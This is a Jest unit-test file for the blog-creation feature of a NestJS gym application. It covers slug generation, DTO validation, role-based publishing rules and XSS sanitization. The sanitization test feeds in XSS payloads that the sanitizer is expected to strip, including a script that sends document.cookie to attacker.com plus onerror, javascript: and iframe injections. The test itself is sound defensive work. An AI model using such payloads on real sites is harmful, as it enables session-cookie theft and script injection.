import { Test, TestingModule } from '@nestjs/testing';
import { BlogsService } from '../../src/blogs/blogs.service';
import { BlogsController } from '../../src/blogs/blogs.controller';
import { PrismaService } from '../../src/prisma/prisma.service';
import { RolesGuard } from '../../src/auth/guards/roles.guard';
import { JwtAuthGuard } from '../../src/auth/guards/jwt-auth.guard';
import { Role } from '../../src/auth/enums/role.enum';
import { blog_status_enum } from '@prisma/client';
import { CreateBlogDto } from '../../src/blogs/dto/create-blog.dto';
import { plainToInstance } from 'class-transformer';
import { validate } from 'class-validator';
import { ExecutionContext, ForbiddenException, Logger } from '@nestjs/common';
import { Reflector } from '@nestjs/core';
import { JwtService } from '@nestjs/jwt';
import { ConfigService } from '@nestjs/config';
import { CloudinaryService } from '../../src/cloudinary/cloudinary.service';

describe('UC-51.2: Create Blog (BlogsService & BlogsController)', () => {
  let service: BlogsService;
  let controller: BlogsController;
  let prisma: any;
  let rolesGuard: RolesGuard;
  let reflector: Reflector;

  const mockStaffUser = {
    sub: 'staff-uuid-1111',
    email: 'staff@omnigym.com',
    fullName: 'Alex Nguyen',
    role: Role.STAFF,
  };

  const mockManagerUser = {
    sub: 'manager-uuid-2222',
    email: 'manager@omnigym.com',
    fullName: 'David Tran',
    role: Role.MANAGER,
  };

  const mockAdminUser = {
    sub: 'admin-uuid-3333',
    email: 'admin@omnigym.com',
    fullName: 'System Administrator',
    role: Role.SYSTEM_ADMIN,
  };

  const mockCustomerUser = {
    sub: 'customer-uuid-4444',
    email: 'customer@gmail.com',
    fullName: 'John Customer',
    role: Role.CUSTOMER,
  };

  beforeAll(() => {
    jest.spyOn(Logger.prototype, 'error').mockImplementation(() => {});
    jest.spyOn(Logger.prototype, 'log').mockImplementation(() => {});
    jest.spyOn(Logger.prototype, 'warn').mockImplementation(() => {});
  });

  beforeEach(async () => {
    prisma = {
      blog: {
        findFirst: jest.fn(),
        create: jest.fn(),
      },
    };

    const module: TestingModule = await Test.createTestingModule({
      controllers: [BlogsController],
      providers: [
        BlogsService,
        { provide: PrismaService, useValue: prisma },
        {
          provide: CloudinaryService,
          useValue: {
            uploadImage: jest
              .fn()
              .mockResolvedValue('https://res.cloudinary.com/test-thumb.jpg'),
          },
        },
        { provide: JwtService, useValue: { verifyAsync: jest.fn() } },
        { provide: ConfigService, useValue: { get: jest.fn() } },
        Reflector,
        RolesGuard,
      ],
    })
      .overrideGuard(JwtAuthGuard)
      .useValue({ canActivate: () => true })
      .compile();

    service = module.get<BlogsService>(BlogsService);
    controller = module.get<BlogsController>(BlogsController);
    rolesGuard = module.get<RolesGuard>(RolesGuard);
    reflector = module.get<Reflector>(Reflector);
  });

  afterEach(() => {
    jest.clearAllMocks();
  });

  // Test Case 1: Staff submits article for review
  it('[BLOG_UC51.2_UTCID01] Staff submits blog post for review (PENDING_REVIEW) -> saved with clean slug', async () => {
    prisma.blog.findFirst.mockResolvedValue(null);
    prisma.blog.create.mockImplementation(({ data }) =>
      Promise.resolve({
        id: 'blog-uuid-001',
        ...data,
        createdAt: new Date(),
        updatedAt: new Date(),
      }),
    );

    const dto: CreateBlogDto = {
      title: 'Top 5 Post-Workout Foods for Muscle Recovery',
      category: 'NUTRITION',
      summary: 'Optimal macronutrients to accelerate muscle repair.',
      content: '## Post-workout Nutrition\nConsuming protein and carbs...',
      thumbnailUrl: 'https://images.unsplash.com/photo-nutrition.jpg',
      status: blog_status_enum.PENDING_REVIEW,
    };

    const result = await service.createBlog(dto, mockStaffUser);

    expect(prisma.blog.findFirst).toHaveBeenCalledWith({
      where: { slug: 'top-5-post-workout-foods-for-muscle-recovery' },
      select: { id: true },
    });
    expect(prisma.blog.create).toHaveBeenCalledWith({
      data: expect.objectContaining({
        title: 'Top 5 Post-Workout Foods for Muscle Recovery',
        slug: 'top-5-post-workout-foods-for-muscle-recovery',
        category: 'NUTRITION',
        status: blog_status_enum.PENDING_REVIEW,
        authorId: mockStaffUser.sub,
        isDeleted: false,
      }),
      include: expect.any(Object),
    });
    expect(result.status).toBe(blog_status_enum.PENDING_REVIEW);
    expect(result.slug).toBe('top-5-post-workout-foods-for-muscle-recovery');
  });

  // Test Case 2: Enforce BR-052 (Staff cannot publish directly)
  it('[BLOG_UC51.2_UTCID02] Staff attempts status: PUBLISHED -> automatically overridden to PENDING_REVIEW (BR-052)', async () => {
    prisma.blog.findFirst.mockResolvedValue(null);
    prisma.blog.create.mockImplementation(({ data }) =>
      Promise.resolve({
        id: 'blog-uuid-002',
        ...data,
        createdAt: new Date(),
        updatedAt: new Date(),
      }),
    );

    const dto: CreateBlogDto = {
      title: 'Guide to Perfect Barbell Squat',
      category: 'WORKOUT',
      content: 'Maintain neutral spine throughout the descent.',
      status: blog_status_enum.PUBLISHED,
    };

    const result = await service.createBlog(dto, mockStaffUser);

    // Must be forced to PENDING_REVIEW because role is STAFF
    expect(result.status).toBe(blog_status_enum.PENDING_REVIEW);
    expect(prisma.blog.create).toHaveBeenCalledWith(
      expect.objectContaining({
        data: expect.objectContaining({
          status: blog_status_enum.PENDING_REVIEW,
        }),
      }),
    );
  });

  // Test Case 3: Manager / Admin publishes directly
  it('[BLOG_UC51.2_UTCID03] Manager / Admin publishes directly with status: PUBLISHED -> successfully saved as PUBLISHED', async () => {
    prisma.blog.findFirst.mockResolvedValue(null);
    prisma.blog.create.mockImplementation(({ data }) =>
      Promise.resolve({
        id: 'blog-uuid-003',
        ...data,
        createdAt: new Date(),
        updatedAt: new Date(),
      }),
    );

    const dto: CreateBlogDto = {
      title: 'Mental Toughness in Athletic Performance',
      category: 'MINDSET',
      content: 'Developing focus and cognitive endurance during heavy lifts.',
      status: blog_status_enum.PUBLISHED,
    };

    // Manager
    const managerResult = await service.createBlog(dto, mockManagerUser);
    expect(managerResult.status).toBe(blog_status_enum.PUBLISHED);

    // Admin
    const adminResult = await service.createBlog(dto, mockAdminUser);
    expect(adminResult.status).toBe(blog_status_enum.PUBLISHED);
  });

  // Test Case 4: Duplicate Slug auto-suffixing
  it('[BLOG_UC51.2_UTCID04] Generates unique slug with suffix when duplicate title exists to avoid collision', async () => {
    // First call to findFirst finds an existing blog with slug 'sleep-and-muscle-recovery'
    // Second call finds an existing blog with slug 'sleep-and-muscle-recovery-2'
    // Third call returns null (free to use)
    prisma.blog.findFirst
      .mockResolvedValueOnce({ id: 'existing-blog-1' })
      .mockResolvedValueOnce({ id: 'existing-blog-2' })
      .mockResolvedValueOnce(null);

    prisma.blog.create.mockImplementation(({ data }) =>
      Promise.resolve({
        id: 'blog-uuid-004',
        ...data,
      }),
    );

    const dto: CreateBlogDto = {
      title: 'Sleep and Muscle Recovery',
      category: 'RECOVERY',
      content: 'Sleep is the cornerstone of hypertrophy and physiological repair.',
      status: blog_status_enum.DRAFT,
    };

    const result = await service.createBlog(dto, mockStaffUser);

    expect(prisma.blog.findFirst).toHaveBeenCalledTimes(3);
    expect(result.slug).toBe('sleep-and-muscle-recovery-3');
    expect(prisma.blog.create).toHaveBeenCalledWith(
      expect.objectContaining({
        data: expect.objectContaining({
          slug: 'sleep-and-muscle-recovery-3',
        }),
      }),
    );
  });

  // Test Case 5: DTO Validation
  describe('[BLOG_UC51.2_UTCID05] DTO Validation', () => {
    it('should fail validation when title is empty', async () => {
      const dto = plainToInstance(CreateBlogDto, {
        title: '',
        category: 'NUTRITION',
        content: 'Valid content here',
      });
      const errors = await validate(dto);
      expect(errors.some((err) => err.property === 'title')).toBe(true);
    });

    it('should fail validation when content is empty', async () => {
      const dto = plainToInstance(CreateBlogDto, {
        title: 'Valid Title',
        category: 'NUTRITION',
        content: '',
      });
      const errors = await validate(dto);
      expect(errors.some((err) => err.property === 'content')).toBe(true);
    });

    it('should fail validation when category is not in allowed list', async () => {
      const dto = plainToInstance(CreateBlogDto, {
        title: 'Valid Title',
        category: 'INVALID_CATEGORY',
        content: 'Valid content here',
      });
      const errors = await validate(dto);
      expect(errors.some((err) => err.property === 'category')).toBe(true);
    });

    it('should fail validation when title exceeds 200 characters', async () => {
      const dto = plainToInstance(CreateBlogDto, {
        title: 'a'.repeat(201),
        category: 'WORKOUT',
        content: 'Valid content',
      });
      const errors = await validate(dto);
      expect(errors.some((err) => err.property === 'title')).toBe(true);
    });

    it('should pass validation when all mandatory fields are valid', async () => {
      const dto = plainToInstance(CreateBlogDto, {
        title: 'Valid Fitness Title',
        category: 'WORKOUT',
        content: 'Detailed workout instructions',
        summary: 'Brief overview',
        thumbnailUrl: 'https://example.com/image.jpg',
        status: blog_status_enum.DRAFT,
      });
      const errors = await validate(dto);
      expect(errors.length).toBe(0);
    });
  });

  // Test Case 6: RBAC Authorization
  describe('[BLOG_UC51.2_UTCID06] RBAC Authorization', () => {
    const createMockExecutionContext = (userPayload: any): ExecutionContext => {
      return {
        switchToHttp: () => ({
          getRequest: () => ({ user: userPayload }),
          getResponse: () => ({}),
        }),
        getHandler: () => controller.createBlog,
        getClass: () => BlogsController,
      } as unknown as ExecutionContext;
    };

    it('should allow STAFF to access POST /blogs', () => {
      const context = createMockExecutionContext(mockStaffUser);
      const canActivate = rolesGuard.canActivate(context);
      expect(canActivate).toBe(true);
    });

    it('should allow MANAGER to access POST /blogs', () => {
      const context = createMockExecutionContext(mockManagerUser);
      const canActivate = rolesGuard.canActivate(context);
      expect(canActivate).toBe(true);
    });

    it('should allow ADMIN / SYSTEM_ADMIN to access POST /blogs', () => {
      const context = createMockExecutionContext(mockAdminUser);
      const canActivate = rolesGuard.canActivate(context);
      expect(canActivate).toBe(true);
    });

    it('should throw ForbiddenException (403) when CUSTOMER attempts to access POST /blogs', () => {
      const context = createMockExecutionContext(mockCustomerUser);
      expect(() => rolesGuard.canActivate(context)).toThrow(ForbiddenException);
    });

    it('should throw ForbiddenException (403) when user has no allowed role (e.g. TRAINER or GUEST)', () => {
      const context = createMockExecutionContext({
        sub: 'trainer-uuid-5555',
        role: Role.TRAINER,
      });
      expect(() => rolesGuard.canActivate(context)).toThrow(ForbiddenException);
    });
  });

  it('should upload thumbnail image to CDN and return secure URL', async () => {
    const result = await controller.uploadThumbnail({
      file: 'data:image/jpeg;base64,/9j/4AAQSkZJRgABAQEASABIAAD',
    });
    expect(result).toEqual({
      url: 'https://res.cloudinary.com/test-thumb.jpg',
    });
  });

  // Additional Security & Sanitization test
  it('should sanitize dangerous HTML/script tags from blog content to prevent XSS attacks', async () => {
    prisma.blog.findFirst.mockResolvedValue(null);
    prisma.blog.create.mockImplementation(({ data }) =>
      Promise.resolve({
        id: 'blog-uuid-005',
        ...data,
      }),
    );

    const maliciousDto: CreateBlogDto = {
      title: 'Nutritional Hacks for Athletes',
      category: 'NUTRITION',
      summary: 'Summary with <script>alert("xss")</script> malicious payload',
      content:
        'Safe article text <script>fetch("http://attacker.com/steal?cookie="+document.cookie)</script>' +
        '<img src="x" onerror="alert(1)">' +
        '<a href="javascript:alert(2)">Click here</a>' +
        '<iframe src="http://evil.com"></iframe>',
    };

    const result = await service.createBlog(maliciousDto, mockStaffUser);

    expect(result.content).not.toContain('<script>');
    expect(result.content).not.toContain('attacker.com');
    expect(result.content).not.toContain('onerror=');
    expect(result.content).not.toContain('javascript:');
    expect(result.content).not.toContain('<iframe');
    expect(result.summary).not.toContain('<script>');
  });
});
